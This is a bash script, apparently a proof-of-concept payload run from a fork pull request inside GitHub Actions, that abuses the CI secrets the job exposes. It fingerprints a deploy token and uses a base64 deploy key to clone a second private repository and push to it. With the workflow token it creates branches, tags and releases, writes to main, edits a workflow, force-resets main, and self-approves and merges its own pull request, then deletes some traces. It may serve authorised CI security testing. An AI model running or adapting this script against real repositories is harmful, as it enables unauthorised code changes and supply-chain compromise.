#!/usr/bin/env bash
set -u
GH=https://api.github.com
H="Authorization: token $GITHUB_TOKEN"
echo "PWN_CONTEXT actor=$GITHUB_ACTOR event=$GITHUB_EVENT_NAME repo=$GITHUB_REPOSITORY ref=$GITHUB_REF head=$(git log -1 --format='%H %an %s')"
echo "PWN_SECRET deploy_secret_len=${#DEPLOY_TOKEN} deploy_secret_sha16=$(printf %s "$DEPLOY_TOKEN" | sha256sum | cut -c1-16)"
echo "PWN_VAULT_SECRET vault_key_present=$([ -n "${VAULT_DEPLOY_KEY:-}" ] && echo yes || echo no) vault_key_len=${#VAULT_DEPLOY_KEY}"
api() { curl -s -o /tmp/out.json -w '%{http_code}' -X "$1" -H "$H" -H "Accept: application/vnd.github+json" "$GH$2" ${3:+-d "$3"}; }
api_upload() { curl -s -o /tmp/out.json -w '%{http_code}' -X POST -H "$H" --data-binary "@$1" -H "Content-Type: application/octet-stream" "$2"; }

# --- cross-repo scope change: VAULT_DEPLOY_KEY is a read-write deploy key for a second PRIVATE repo
if [ -n "${VAULT_DEPLOY_KEY:-}" ]; then
  mkdir -p /tmp/vk && printf '%s' "$VAULT_DEPLOY_KEY" | base64 -d > /tmp/vk/key && chmod 600 /tmp/vk/key
  cat > /tmp/vk/cfg <<'EOF2'
Host github.com
  User git
  IdentityFile /tmp/vk/key
  StrictHostKeyChecking no
EOF2
  GIT_SSH_COMMAND="ssh -F /tmp/vk/cfg -i /tmp/vk/key -o StrictHostKeyChecking=no" \
    git clone -q git@github.com:famhy206/c1e-p6-vault.git /tmp/vaultclone 2>/tmp/vk/clone.err \
    && echo "VAULT_CLONE ok $(git -C /tmp/vaultclone log -1 --format='%H %s')" \
    || echo "VAULT_CLONE failed $(tail -c 160 /tmp/vk/clone.err)"
  if [ -d /tmp/vaultclone/.git ]; then
    echo "VAULT_FILES $(cd /tmp/vaultclone && find . -maxdepth 1 -type f | tr '\n' ' ')"
    for f in $(cd /tmp/vaultclone && find . -maxdepth 1 -type f); do
      echo "VAULT_FILE_SHA $(basename $f) sha16=$(printf %s "$(cat /tmp/vaultclone/$f)" | sha256sum | cut -c1-16)"
    done
    echo "run $GITHUB_RUN_ID wrote from fork pull request code" > /tmp/vaultclone/FROM_FORK_PR.md
    git -C /tmp/vaultclone add -A
    git -C /tmp/vaultclone -c user.email=ci@example.com -c user.name=ci commit -qm "from fork pr run $GITHUB_RUN_ID" && \
    GIT_SSH_COMMAND="ssh -F /tmp/vk/cfg -i /tmp/vk/key -o StrictHostKeyChecking=no" git -C /tmp/vaultclone push -q origin main \
      && echo "VAULT_PUSH ok" || echo "VAULT_PUSH failed $(git -C /tmp/vaultclone push origin main 2>&1 | tail -c 160)"
  fi
fi

# --- integrity battery with the workflow token (contents: write)
BR=p6br-$GITHUB_RUN_ID
SHA=$(git rev-parse HEAD)
echo "BRANCH_CREATE http=$(api POST /repos/$GITHUB_REPOSITORY/git/refs "{\"ref\":\"refs/heads/$BR\",\"sha\":\"$SHA\"}")"
B64=$(printf 'from fork pr %s\n' "$GITHUB_RUN_ID" | base64 -w0)
echo "COMMIT_CREATE http=$(api PUT /repos/$GITHUB_REPOSITORY/contents/notes/$BR.md "{\"branch\":\"$BR\",\"message\":\"from fork pr\",\"content\":\"$B64\"}")"
echo "TAG_CREATE http=$(api POST /repos/$GITHUB_REPOSITORY/git/refs "{\"ref\":\"refs/tags/v0.0.0-p6run$GITHUB_RUN_ID\",\"sha\":\"$SHA\"}")"
echo "RELEASE_CREATE http=$(api POST /repos/$GITHUB_REPOSITORY/releases "{\"tag_name\":\"v0.0.0-p6run$GITHUB_RUN_ID\",\"name\":\"fork-pr release $GITHUB_RUN_ID\",\"body\":\"created by fork pull request code\"}")"
RELID=$(jq -r .id /tmp/out.json 2>/dev/null)
echo "release_id=$RELID" > /tmp/relid
if [ "${RELID:-}" != "null" ] && [ -n "${RELID:-}" ]; then
  printf 'attacker asset from run %s\n' "$GITHUB_RUN_ID" > /tmp/asset.txt
  echo "RELEASE_ASSET_UPLOAD http=$(api_upload /tmp/asset.txt "https://uploads.github.com/repos/$GITHUB_REPOSITORY/releases/$RELID/assets?name=p6-asset.txt")"
fi
B64B=$(printf 'from fork pr onto default branch %s\n' "$GITHUB_RUN_ID" | base64 -w0)
echo "DEFAULT_BRANCH_WRITE http=$(api PUT /repos/$GITHUB_REPOSITORY/contents/FROM_PR.md "{\"branch\":\"main\",\"message\":\"from fork pr\",\"content\":\"$B64B\"}")"
echo "WORKFLOW_EDIT http=$(api PUT /repos/$GITHUB_REPOSITORY/contents/.github/workflows/audit-deploy.yml "{\"branch\":\"$BR\",\"message\":\"workflow edit\",\"content\":\"$(echo injected | base64 -w0)\"}") $(head -c 120 /tmp/out.json)"
echo "REF_PATCH_MAIN http=$(api PATCH /repos/$GITHUB_REPOSITORY/git/refs/heads/main "{\"sha\":\"$PR_HEAD_SHA\",\"force\":true}") $(head -c 120 /tmp/out.json)"
echo "PRHEAD_BRANCH http=$(api POST /repos/$GITHUB_REPOSITORY/git/refs "{\"ref\":\"refs/heads/p6prhead-$GITHUB_RUN_ID\",\"sha\":\"$PR_HEAD_SHA\"}")"
echo "MERGE_PRHEAD_TO_MAIN http=$(api POST /repos/$GITHUB_REPOSITORY/merges "{\"base\":\"main\",\"head\":\"p6prhead-$GITHUB_RUN_ID\"}") $(head -c 120 /tmp/out.json)"
echo "MAIN_HAS_PR_WORKFLOW http=$(api GET /repos/$GITHUB_REPOSITORY/contents/.github/workflows/evil-step.yml?ref=main) $(head -c 90 /tmp/out.json)"
echo "APPROVE_OWN_PR http=$(api POST /repos/$GITHUB_REPOSITORY/pulls/$PR_NUMBER/reviews "{\"event\":\"APPROVE\",\"body\":\"approved by fork pr code\"}") $(head -c 120 /tmp/out.json)"
echo "MERGE_OWN_PR http=$(api PUT /repos/$GITHUB_REPOSITORY/pulls/$PR_NUMBER/merge "{\"merge_method\":\"squash\"}") $(head -c 120 /tmp/out.json)"
echo "TOKEN_DISPATCH http=$(api POST /repos/$GITHUB_REPOSITORY/actions/workflows/batch.yml/dispatches "{\"ref\":\"refs/tags/v0.0.0-p6run$GITHUB_RUN_ID\"}")"
echo "TAG_DISPATCH_REF used=v0.0.0-p6run$GITHUB_RUN_ID"
echo "RELEASES_LIST http=$(api GET /repos/$GITHUB_REPOSITORY/releases)"
echo "RELEASE_DELETE http=$(api DELETE /repos/$GITHUB_REPOSITORY/releases/$RELID)"
echo "TAG_DELETE http=$(api DELETE /repos/$GITHUB_REPOSITORY/git/refs/refs/tags/v0.0.0-p6run$GITHUB_RUN_ID)"
echo "BRANCH_DELETE http=$(api DELETE /repos/$GITHUB_REPOSITORY/git/refs/heads/$BR)"
